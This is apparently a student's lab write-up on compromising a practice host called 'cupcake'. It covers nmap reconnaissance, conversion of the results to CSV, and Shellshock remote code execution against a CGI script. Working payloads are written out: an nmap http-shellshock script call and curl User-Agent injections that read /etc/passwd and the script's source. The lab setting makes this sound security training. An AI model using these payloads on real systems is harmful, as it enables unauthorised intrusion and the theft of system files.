# Activity 4.1: Exploiting Cupcake
## Active Recon
- I ran an nmap scan on the target, cupcake.shire.org, at 10.0.5.23 for ports 1-6000 to find running services. 
  - The command I used is ```sudo nmap -A -sV -O -p 1-6000 10.0.5.23```
- The scan revealed the open ports and services running, which were OpenSSH 5.3 on port 22, and Apache httpd 2.2.15.
- I also found that Linux 2.6.32 is running on the machine.
- With an online search, I was able to determine that the CentOS version running is version 6.X. It is difficult to determine the exact release.
  - The source I used can be found [here](https://cbs.centos.org/koji/rpminfo?rpmID=3578)
- I also navigated to the httpd apache server on a web browser to access the cgi-bin/status file.

## Using nmaptocsv
- I installed ```nmaptocsv``` using the commands ```sudo apt update```, ```sudo apt install python3-pip```, and ```sudo pip install nmaptocsv``` in that order.
- I then ran the command ```sudo nmap -sT -sV -p 1-1000 10.0.5.23 -Pn -oG top1000.txt  ``` to scan ports 1-1000 on 10.0.5.23 and output the results into top1000.txt in a greppable format 
- I then used the command ```nmaptocsv -i top1000.txt -d ","``` to output the contents of top1000.txt in a csv format, which I was able to copy into a spreadsheet

## Vulnerability Detection

## Remote Code Execution
- One command that I used to remotely execute commands is nmap. I used this command: ```sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/uname -s -r -v" 10.0.5.23```
  - That command uses nmap arguments to remotely execute the ```uname``` command to retrieve the running kernel version.
- One command that I used to remotely execute commands is curl. 
- I used the command ```curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd' bash -s :'' http://10.0.5.23/cgi-bin/status```
  - That command execute a chosen command, by exploiting the webserver. The command uses the ```cat``` command to output the contents of the /etc/passwd file
- I also used this command: ```curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat status' bash -s :'' http://10.0.5.23/cgi-bin/status```
  - The command uses curl to navigate the files of 10.0.5.23 to use execute a chosen command, by exploiting the webserver. The command uses the ```cat``` command to output the code behind the status cgi




